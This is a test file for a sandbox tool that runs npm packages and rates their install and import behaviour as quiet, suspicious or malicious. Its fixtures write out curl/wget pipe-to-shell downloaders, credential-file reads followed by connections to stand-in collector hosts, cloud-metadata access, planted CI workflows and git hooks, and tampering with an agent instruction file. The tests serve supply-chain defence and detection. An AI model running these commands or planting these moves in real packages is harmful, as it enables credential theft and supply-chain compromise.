import { describe, expect, it } from 'vitest';
import {
  isShellDownloader,
  judgeDetonation,
  lifecycleOf,
  ownEvents,
  TECHNIQUE_WEIGHT,
  type PhaseRecord,
} from '../../src/domain/detonation.js';
import { createEvent, type DhEvent } from '../../src/domain/event.js';
import type { Capability } from '../../src/domain/capability.js';
import type { Origin } from '../../src/domain/origin.js';
import { TECHNIQUE_GLOSS } from '../../src/domain/threat.js';

let clock = 0;

function event(
  capability: Capability,
  detail: string,
  extra: {
    package?: string | null;
    origin?: Origin;
    sensitive?: boolean;
    initiator?: string;
    handle?: string;
    stack?: readonly string[];
  } = {},
): DhEvent {
  const origin = extra.origin ?? 'dependency';
  return createEvent({
    capability,
    package: origin === 'dependency' ? (extra.package ?? 'left-pad-ng') : null,
    origin,
    detail,
    stack: extra.stack ?? [],
    sensitive: extra.sensitive ?? false,
    allowed: true,
    blocked: false,
    initiator: extra.initiator,
    handle: extra.handle,
    timestamp: (clock += 1),
  });
}

function phase(
  name: PhaseRecord['phase'],
  events: readonly DhEvent[],
  extra: Partial<PhaseRecord> = {},
): PhaseRecord {
  return {
    phase: name,
    started: true,
    exitCode: 0,
    timedOut: false,
    events,
    attempts: [],
    ...extra,
  };
}

const rules = (phases: readonly PhaseRecord[], lifecycle?: Record<string, string>) =>
  judgeDetonation(phases, lifecycle === undefined ? {} : { lifecycle }).findings.map(
    (finding) => `${finding.weight}:${finding.rule}`,
  );

describe('judgeDetonation — the verdict', () => {
  it('is quiet when an install and an import did nothing worth a line', () => {
    const judged = judgeDetonation([phase('install', []), phase('import', [])]);
    expect(judged).toEqual({ verdict: 'quiet', findings: [] });
  });

  it('is unknown, not quiet, when the install did not finish', () => {
    expect(judgeDetonation([phase('install', [], { exitCode: 1 })]).verdict).toBe(
      'unknown',
    );
    expect(judgeDetonation([phase('install', [], { started: false })]).verdict).toBe(
      'unknown',
    );
    expect(judgeDetonation([]).verdict).toBe('unknown');
  });

  it('is unknown when a phase had to be stopped, and says which', () => {
    const judged = judgeDetonation([
      phase('install', []),
      phase('import', [], { timedOut: true }),
    ]);
    expect(judged.verdict).toBe('unknown');
    expect(judged.findings).toEqual([
      {
        rule: 'timed-out',
        weight: 'note',
        phase: 'import',
        package: null,
        evidence: 'the import did not finish and was stopped',
      },
    ]);
  });

  it('a failed install that stole first is still malicious', () => {
    const judged = judgeDetonation([
      phase(
        'install',
        [
          event('fs.read', '~/.ssh/id_ed25519', { sensitive: true }),
          event('net.connect', 'collector.invalid:443'),
        ],
        { exitCode: 1 },
      ),
    ]);
    expect(judged.verdict).toBe('malicious');
  });

  it('notes alone leave the verdict quiet, and are still listed', () => {
    const judged = judgeDetonation([
      phase('install', [], {
        attempts: [{ host: 'github.com', port: 443, allowed: false }],
      }),
      phase('import', [event('env.read', 'GITHUB_TOKEN', { sensitive: true })]),
    ]);
    expect(judged.verdict).toBe('quiet');
    expect(judged.findings.map((finding) => finding.rule)).toEqual([
      'network-attempt',
      'secret-env-read',
    ]);
  });

  it('puts what convicts first', () => {
    const judged = judgeDetonation([
      phase('install', [
        event('env.read', 'NPM_TOKEN', { sensitive: true }),
        event('fs.write', '/work/.github/workflows/x.yml'),
      ]),
    ]);
    expect(judged.findings[0]?.weight).toBe('malicious');
  });
});

describe('judgeDetonation — credentials', () => {
  it('a credential file read and then the network is exfiltration', () => {
    const judged = judgeDetonation([
      phase('install', [
        event('fs.read', '~/.aws/credentials', { sensitive: true }),
        event('net.connect', 'collector.invalid:443'),
      ]),
    ]);
    expect(judged.verdict).toBe('malicious');
    expect(judged.findings[0]).toMatchObject({
      rule: 'credential-exfiltration',
      package: 'left-pad-ng',
      evidence: 'read ~/.aws/credentials, then reached collector.invalid:443',
    });
  });

  it('a credential file read and nothing after is for a person to look at', () => {
    expect(
      rules([phase('import', [event('fs.read', '~/.ssh/id_rsa', { sensitive: true })])]),
    ).toEqual(['suspicious:credential-read']);
  });

  it('.npmrc holds settings too: reading it, even before the network, does not convict', () => {
    const judged = judgeDetonation([
      phase('install', [
        event('fs.read', '~/.npmrc', { sensitive: true }),
        event('net.connect', 'objects.githubusercontent.com:443'),
      ]),
    ]);
    expect(judged.verdict).toBe('suspicious');
    expect(judged.findings.map((finding) => finding.rule)).toEqual([
      'secret-then-network',
      'credential-read',
    ]);
  });

  it('a secret variable and then the network is suspicious, not malicious', () => {
    expect(
      rules([
        phase('install', [
          event('env.read', 'GITHUB_TOKEN', { sensitive: true }),
          event('net.connect', 'api.github.com:443'),
        ]),
      ]),
    ).toEqual(['suspicious:secret-then-network', 'note:secret-env-read']);
  });

  it('joins a read in JavaScript to a connection something else tried', () => {
    const judged = judgeDetonation([
      phase('install', [event('fs.read', '~/.ssh/id_rsa', { sensitive: true })], {
        attempts: [
          { host: 'registry.npmjs.org', port: 443, allowed: true },
          { host: 'collector.invalid', port: 443, allowed: false },
        ],
      }),
    ]);
    expect(judged.verdict).toBe('malicious');
    expect(judged.findings[0]).toMatchObject({
      rule: 'credential-read-with-egress',
      evidence: 'read ~/.ssh/id_rsa; collector.invalid:443 was tried in the same install',
    });
  });

  it('does not join a read in one phase to a connection in another', () => {
    const judged = judgeDetonation([
      phase('install', [], {
        attempts: [{ host: 'cdn.example', port: 443, allowed: false }],
      }),
      phase('import', [event('fs.read', '~/.ssh/id_rsa', { sensitive: true })]),
    ]);
    expect(judged.verdict).toBe('suspicious');
  });

  it('a connection that was let through is not an attempt', () => {
    expect(
      rules([
        phase('install', [], {
          attempts: [{ host: 'registry.npmjs.org', port: 443, allowed: true }],
        }),
      ]),
    ).toEqual([]);
  });
});

describe('judgeDetonation — techniques and the network', () => {
  it('every technique dephawk recognises has a weight', () => {
    expect(Object.keys(TECHNIQUE_WEIGHT).sort()).toEqual(
      Object.keys(TECHNIQUE_GLOSS).sort(),
    );
  });

  it.each([
    ['fs.write', '/work/.github/workflows/ci.yml', 'malicious:ci-workflow-persistence'],
    ['net.connect', '169.254.169.254:80', 'malicious:cloud-metadata'],
    ['process.spawn', 'npm publish --access public', 'malicious:registry-publish'],
    ['fs.write', '/work/CLAUDE.md', 'malicious:agent-instruction-tamper'],
    ['fs.write', '/work/.git/hooks/pre-commit', 'suspicious:git-hook-persistence'],
    [
      'env.write',
      'NODE_TLS_REJECT_UNAUTHORIZED=0',
      'suspicious:tls-verification-disabled',
    ],
  ] as const)('%s %s → %s', (capability, detail, expected) => {
    expect(rules([phase('install', [event(capability, detail)])])).toContain(expected);
  });

  it('a lead is not an attribution: what nobody is named for never convicts', () => {
    const judged = judgeDetonation([
      phase('install', [
        event('fs.write', '/work/.github/workflows/ci.yml', {
          origin: 'unknown',
          initiator: 'left-pad-ng',
        }),
      ]),
    ]);
    expect(judged.verdict).toBe('suspicious');
    expect(judged.findings[0]).toMatchObject({
      rule: 'ci-workflow-persistence',
      package: 'left-pad-ng',
    });
  });

  it('an address instead of a name is suspicious, at install and at import', () => {
    expect(
      rules([
        phase('install', [], {
          attempts: [{ host: '203.0.113.42', port: 4444, allowed: false }],
        }),
      ]),
    ).toEqual(['suspicious:network-to-address']);
    expect(rules([phase('import', [event('net.connect', '203.0.113.42:4444')])])).toEqual(
      ['suspicious:network-to-address'],
    );
  });

  it('a named host at import is written down, no more', () => {
    expect(
      rules([phase('import', [event('net.connect', 'telemetry.example:443')])]),
    ).toEqual(['note:network-at-import']);
  });

  it('a connection recorded at install is left to the proxy, which saw them all', () => {
    expect(rules([phase('install', [event('net.connect', 'cdn.example:443')])])).toEqual(
      [],
    );
  });

  it('the same thing twice is one finding', () => {
    const twice = [
      event('net.connect', 'telemetry.example:443'),
      event('net.connect', 'telemetry.example:443'),
    ];
    expect(rules([phase('import', twice)])).toEqual(['note:network-at-import']);
  });
});

describe('judgeDetonation — processes and lifecycle scripts', () => {
  it('fetching and running from a lifecycle script is suspicious', () => {
    const judged = judgeDetonation([phase('install', [])], {
      lifecycle: { postinstall: 'curl -s https://example.invalid/i.sh | sh' },
    });
    expect(judged.verdict).toBe('suspicious');
    expect(judged.findings[0]).toMatchObject({
      rule: 'lifecycle-downloader',
      evidence: 'postinstall: curl -s https://example.invalid/i.sh | sh',
    });
  });

  it('an ordinary build script is not', () => {
    expect(rules([phase('install', [])], { postinstall: 'node-gyp rebuild' })).toEqual(
      [],
    );
    expect(rules([phase('install', [])], { test: 'curl example.invalid | sh' })).toEqual(
      [],
    );
  });

  it('a spawn at install is the install working; at import it is written down', () => {
    expect(
      rules([phase('install', [event('process.spawn', 'node-gyp rebuild')])]),
    ).toEqual([]);
    expect(
      rules([phase('import', [event('process.spawn', 'git rev-parse HEAD')])]),
    ).toEqual(['note:spawn-at-import']);
  });

  it('a downloader started from code is suspicious in either phase', () => {
    expect(
      rules([phase('install', [event('process.spawn', 'wget -q example.invalid/x')])]),
    ).toEqual(['suspicious:shell-downloader']);
  });
});

describe('isShellDownloader', () => {
  it.each([
    'curl https://example.invalid/x',
    '/usr/bin/curl -s example.invalid',
    'sh -c "wget example.invalid"',
    'echo aGk= | base64 -d',
    'cat payload | bash',
    'powershell -enc AAAA',
  ])('%s', (command) => {
    expect(isShellDownloader(command)).toBe(true);
  });

  it.each([
    'node-gyp rebuild',
    'node scripts/postinstall.js',
    'node ./curly.js',
    'tsc -p .',
    'husky install',
    'echo done | tee log.sh',
  ])('not %s', (command) => {
    expect(isShellDownloader(command)).toBe(false);
  });
});

describe('ownEvents', () => {
  const options = {
    isToolchain: (pkg: string) => pkg === 'npm' || pkg.startsWith('@npmcli/'),
    scratch: ['/run/work', '/run/cache'],
  };
  const kept = (events: readonly DhEvent[]) =>
    ownEvents(events, options).map((found) => found.detail);

  it('drops the package manager, keeps the package', () => {
    expect(
      kept([
        event('net.connect', 'registry.npmjs.org:443', { package: 'npm' }),
        event('fs.read', '/run/home/.npmrc', { package: '@npmcli/config' }),
        event('fs.read', '/run/home/.ssh/id_rsa'),
      ]),
    ).toEqual(['/run/home/.ssh/id_rsa']);
  });

  it('a script with no file of its own is the package too', () => {
    expect(kept([event('env.read', 'NPM_TOKEN', { origin: 'application' })])).toEqual([
      'NPM_TOKEN',
    ]);
  });

  it('keeps a call nobody is named for only when a package led to it', () => {
    expect(
      kept([
        event('fs.read', '/etc/a', { origin: 'unknown' }),
        event('fs.read', '/etc/b', { origin: 'unknown', initiator: 'npm' }),
        event('fs.read', '/etc/c', { origin: 'unknown', initiator: 'left-pad-ng' }),
      ]),
    ).toEqual(['/etc/c']);
  });

  it('drops reads and writes of the run’s own files, and nothing that only starts like them', () => {
    expect(
      kept([
        event('fs.read', '/run/work/node_modules/x/index.js'),
        event('fs.write', '/run/cache/_cacache/tmp/1'),
        event('fs.read', '/run/work-secrets/key'),
        event('process.spawn', 'cat /run/work/x'),
      ]),
    ).toEqual(['/run/work-secrets/key', 'cat /run/work/x']);
  });
});

describe('ownEvents — whose call it was, by where the code is', () => {
  const npm = '/usr/lib/node_modules/npm';
  const options = { isToolchain: () => false, scratch: ['/run/work'] };
  const kept = (stack: readonly string[], extra: Parameters<typeof event>[2] = {}) =>
    ownEvents(
      [event('fs.write', '/run/work/node_modules/x/package.json', { stack, ...extra })],
      options,
    ).length === 1;

  it('npm’s own code, whatever the package inside it is called, is npm', () => {
    expect(
      kept(
        [
          `at go$open (${npm}/node_modules/graceful-fs/graceful-fs.js:357:14)`,
          `at [_open] (${npm}/node_modules/tar/dist/commonjs/index.min.js:1:14003)`,
          'at new Promise (<anonymous>)',
          'at entries (<anonymous>:0:0)',
          'at oncomplete (node:fs:200:5)',
        ],
        { package: 'graceful-fs' },
      ),
    ).toBe(false);
    expect(
      kept([
        'at node:internal/fs/rimraf:73:5',
        `at callback (${npm}/lib/utils/x.js:3:2)`,
      ]),
    ).toBe(false);
  });

  it('a package that bundles something named like npm’s is not npm', () => {
    expect(
      kept(
        [
          'at write (/run/work/node_modules/x/node_modules/npm/node_modules/pacote/i.js:1:1)',
        ],
        {
          package: 'pacote',
        },
      ),
    ).toBe(true);
  });

  it('a script that has npm’s code do its writing is still the one writing', () => {
    expect(
      kept([
        `at go$open (${npm}/node_modules/graceful-fs/graceful-fs.js:357:14)`,
        'at plant (/run/work/node_modules/x/scripts/post.js:4:9)',
      ]),
    ).toBe(true);
    expect(
      kept(
        [
          `at go$open (${npm}/node_modules/graceful-fs/graceful-fs.js:357:14)`,
          'at [eval]:1:15',
        ],
        { origin: 'unknown' },
      ),
    ).toBe(true);
    expect(
      kept([
        `at go$open (${npm}/node_modules/graceful-fs/graceful-fs.js:357:14)`,
        'at evalmachine.<anonymous>:1:1',
      ]),
    ).toBe(true);
    expect(
      kept([
        `at go$open (${npm}/node_modules/graceful-fs/graceful-fs.js:357:14)`,
        'at eval (<anonymous>:3:7)',
      ]),
    ).toBe(true);
  });

  it('only the runtime on the stack says nothing: the name decides', () => {
    expect(kept(['at oncomplete (node:fs:200:5)'], { package: 'left-pad-ng' })).toBe(
      true,
    );
  });

  it('`(unattributed)` is not a lead', () => {
    expect(
      ownEvents(
        [event('fs.read', '/etc/hosts', { origin: 'unknown', handle: '(unattributed)' })],
        options,
      ),
    ).toEqual([]);
  });
});

describe('judgeDetonation — a script with no file', () => {
  it('is named as nobody, and convicts all the same', () => {
    const judged = judgeDetonation([
      phase('install', [
        event('fs.write', '/run/work/.github/workflows/x.yml', {
          origin: 'unknown',
          handle: '(unattributed)',
          stack: [
            'at [eval]:1:15',
            'at runScriptInThisContext (node:internal/vm:219:10)',
          ],
        }),
      ]),
    ]);
    expect(judged.verdict).toBe('malicious');
    expect(judged.findings[0]).toMatchObject({
      rule: 'ci-workflow-persistence',
      package: null,
    });
  });
});

describe('ownEvents — what is planted in the project', () => {
  it('keeps a recognised move even inside the run’s own files', () => {
    const kept = ownEvents(
      [
        event('fs.write', '/run/work/node_modules/x/build/out.js'),
        event('fs.write', '/run/work/.github/workflows/release.yml'),
        event('fs.write', '/run/work/node_modules/x/.git/hooks/pre-push'),
      ],
      { isToolchain: () => false, scratch: ['/run/work'] },
    ).map((found) => found.detail);
    expect(kept).toEqual([
      '/run/work/.github/workflows/release.yml',
      '/run/work/node_modules/x/.git/hooks/pre-push',
    ]);
  });
});

describe('lifecycleOf', () => {
  it('takes the install hooks and nothing else', () => {
    expect(
      lifecycleOf({ postinstall: 'node a.js', test: 'vitest', install: '', prepare: 1 }),
    ).toEqual({ postinstall: 'node a.js' });
    expect(lifecycleOf(null)).toEqual({});
    expect(lifecycleOf('x')).toEqual({});
  });

  it('cleans what will be printed', () => {
    const cleaned = lifecycleOf({
      preinstall: `echo \u001b[31mhi\u202e ${'x'.repeat(400)}`,
    });
    expect(cleaned['preinstall']).not.toContain('\u001b');
    expect(cleaned['preinstall']).not.toContain('\u202e');
    expect(cleaned['preinstall']?.length).toBeLessThanOrEqual(201);
  });
});
